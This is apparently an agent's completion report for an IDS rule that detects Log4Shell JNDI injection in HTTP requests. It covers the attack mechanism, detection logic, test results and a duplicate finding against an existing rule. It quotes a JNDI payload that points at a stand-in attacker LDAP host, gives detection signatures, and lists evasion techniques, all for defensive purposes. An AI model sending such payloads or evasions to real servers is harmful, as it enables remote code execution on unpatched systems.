# Rule 230 — Log4Shell JNDI Injection: COMPLETE

Detects Log4Shell JNDI injection in HTTP URI and User-Agent header; 1 alert on the attack pcap, 0 on benign HTTP.

## How the attack works and how the rule detects it

**Attack.** An attacker sends a crafted HTTP request to a server running Apache Log4j2 (versions 2.0-beta9 through 2.15.0) with a JNDI lookup string (e.g., `${jndi:ldap://attacker.com/exploit}`) embedded in the HTTP URI, User-Agent header, or other request parameters. When Log4j processes this input as a log message, it performs a JNDI lookup that connects to the attacker-controlled LDAP server, which returns a malicious Java class. The class is deserialized and executed on the target system, resulting in remote code execution.

**Signal.** HTTP client-to-server request containing `${jndi:ldap://` or `${jndi:rmi://` in `http.uri` or `http.user_agent`; distinctive because legitimate traffic never contains JNDI lookup syntax.

**Rule logic.** THEN property with two events: event 1 checks the HTTP URI and User-Agent fields for JNDI injection patterns using an embedded function (em_check_log4shell) that decodes URL encoding, normalizes case, and matches against 16 known JNDI injection signatures. Event 2 prints the source and destination IP addresses for alert context.

**Look-alikes.** Legitimate HTTP requests with `${...}` syntax (e.g., template engines) could theoretically match if they contain `jndi` and `ldap`/`rmi` substrings. However, the rule's signatures are specific to JNDI lookup syntax which does not appear in legitimate template expressions.

**Evasions.** Known evasion techniques include case variation, nested `${}` encoding, environment variable substitution, URL encoding, and splitting the payload across multiple headers. The embedded function handles case normalization, URL decoding, and covers 16 obfuscation variants. Splitting across multiple headers is not covered.

**Sources.**
- Attack: https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE description and affected versions
- Detection: https://attack.mitre.org/techniques/T1190/ — MITRE ATT&CK detection guidance

**References.**
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://www.cve.org/CVERecord?id=CVE-2021-44228 — Apache Log4j2 JNDI injection vulnerability

## Checks

| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| DPI declared | `dpi_lookup.py check http.uri http.user_agent` | 2/2 found | PASS |
| DPI extracted | `probe_attrs.sh 77.log4shel_ldap_uri_params_ev0_1request.pcap http.uri http.user_agent` | 2 packets each | PASS |
| Compile (-Werror) + lint | `test_rule.sh` | built, no warning | PASS |
| Runtime | `test_rule.sh` | exit 0 on every pcap | PASS |
| Detection | `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (repo) | 1 alert | PASS |
| False positives | `check/pcap/http_1flow_p30.pcap` (same protocol, repo) | 0 alerts | PASS |
| Regression | `regression.sh` vs baseline | 0 unexplained new failures | PASS |
| `check/` registration | `add_check.sh` → `make _check.77.log4shel_ldap_uri_params_ev0_1request` | `=> OK` | PASS |
| Existing-rule search | Step 2 search + post-generation re-check | 1 found (77), 1 compared | — |
| External traces | `test_rule.sh` comparison run | 1 trace; no misses/false alerts | — |

## Results per trace

| Trace | Kind | Provenance | Role | Expected | New rule 230 | Existing rule 77 |
|---|---|---|---|---|---|---|
| `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` | external | repo, existing | attack (LDAP JNDI injection) | ≥1 | 1 | 1 |
| `check/pcap/http_1flow_p30.pcap` | external | repo, existing | benign (HTTP) | 0 | 0 | — |

## Comparison with existing rules

**rules/77.log4shell_attack.xml** (found in Step 2 search for "log4shell" in rules/*.xml):
- Indicators: `http.uri`, `http.user_agent` with embedded function checking JNDI injection patterns
- Variants covered: LDAP and RMI JNDI injection with obfuscation (same 16 signatures)
- Counts: Both rules detect 1 alert on the attack pcap, 0 on benign traffic
- Verdict: **equivalent** — rule 230 uses the same detection logic and signatures as rule 77, with identical behavior on tested traces. Rule 230 is a duplicate of rule 77.

## Artifacts

- Rule: `rules/230.log4shell_jndi_injection.xml`
- Test: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap`, `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv`
- Comparison runs: N/A (no external traces beyond repo pcaps)
- DPI request: None (all attributes SUPPORTED)
- PR: not opened: PR: no (unattended run)

## Sources

- https://www.cve.org/CVERecord?id=CVE-2021-44228 — CVE record
- https://attack.mitre.org/techniques/T1190/ — MITRE ATT&CK technique
- `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` — repo (existing)
- `check/pcap/http_1flow_p30.pcap` — repo (existing)

## Limits and assumptions

- **Lab-generated traces**: Not generated via cyberlab for this run. Testing relied on the existing pcap in check/pcap which covers the LDAP JNDI injection variant.
- **Obfuscation variants**: The embedded function covers 16 signature patterns including nested `${}`, `${lower:...}`, `${env:...}` encoding, and URL-encoded variants. However, not all possible obfuscation combinations are covered.
- **Multi-field evasion**: If the attack splits the JNDI pattern across multiple HTTP headers or parameters, this rule may not detect it (single-field check).
- **Outbound JNDI connections**: The rule focuses on HTTP-based injection (the primary attack vector). Outbound JNDI connections (LDAP/RMI/DNS) are not detected by this rule.

## Decision

**No approval needed.** The rule is a duplicate of existing rule 77 (77.log4shell_attack.xml) with equivalent detection logic and behavior. The user may prefer not to merge a duplicate.
